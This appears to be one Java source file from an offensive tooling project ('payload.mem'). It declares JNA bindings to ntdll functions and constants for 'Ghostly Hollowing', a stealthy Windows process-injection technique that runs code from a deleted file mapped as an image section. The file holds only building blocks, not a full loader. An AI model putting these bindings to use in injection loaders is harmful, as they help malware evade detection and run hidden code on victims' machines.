package dev.jbootstrap.payload.mem;

import java.util.Arrays;
import java.util.List;

import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.Pointer;
import com.sun.jna.Structure;
import com.sun.jna.platform.win32.WinNT.HANDLE;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.ptr.PointerByReference;
import com.sun.jna.win32.StdCallLibrary;

/**
 * ntdll for Ghostly Hollowing — loaded <b>without</b> W32 UNICODE mapper
 * (otherwise JNA looks up NtCreateSectionW etc. and corrupts calls).
 */
final class NativeGhost {

    static final int SEC_IMAGE = 0x01000000;
    static final int SECTION_ALL_ACCESS = 0x000F001F;
    static final int PAGE_READONLY = 0x02;
    static final int ViewShare = 1;
    static final int FileDispositionInformation = 13;
    static final int PEB_IMAGE_BASE = 0x10;
    /** STATUS_IMAGE_NOT_AT_BASE — still OK for mapped images. */
    static final int STATUS_IMAGE_NOT_AT_BASE = 0x40000003;

    private NativeGhost() {}

    static boolean ntOk(int status) {
        return status >= 0;
    }

    static String ntHex(int status) {
        return "0x" + Integer.toHexString(status);
    }

    public static class FILE_DISPOSITION_INFORMATION extends Structure {
        public byte DeleteFile;

        @Override
        protected List<String> getFieldOrder() {
            return Arrays.asList("DeleteFile");
        }
    }

    public static class IO_STATUS_BLOCK extends Structure {
        public Pointer Status;
        public Pointer Information;

        @Override
        protected List<String> getFieldOrder() {
            return Arrays.asList("Status", "Information");
        }
    }

    public interface Ntdll extends StdCallLibrary {
        /** No W32APIOptions — ntdll names must not get a W suffix. */
        Ntdll INSTANCE = Native.load("ntdll", Ntdll.class);

        int NtSetInformationFile(
                HANDLE fileHandle,
                IO_STATUS_BLOCK ioStatusBlock,
                FILE_DISPOSITION_INFORMATION fileInformation,
                int length,
                int fileInformationClass);

        int NtCreateSection(
                PointerByReference sectionHandle,
                int desiredAccess,
                Pointer objectAttributes,
                Pointer maximumSize,
                int sectionPageProtection,
                int allocationAttributes,
                HANDLE fileHandle);

        int NtMapViewOfSection(
                HANDLE sectionHandle,
                HANDLE processHandle,
                PointerByReference baseAddress,
                long zeroBits,
                long commitSize,
                Pointer sectionOffset,
                Memory viewSize,
                int inheritDisposition,
                int allocationType,
                int win32Protect);

        int NtUnmapViewOfSection(HANDLE processHandle, Pointer baseAddress);

        int NtClose(HANDLE handle);
    }
}
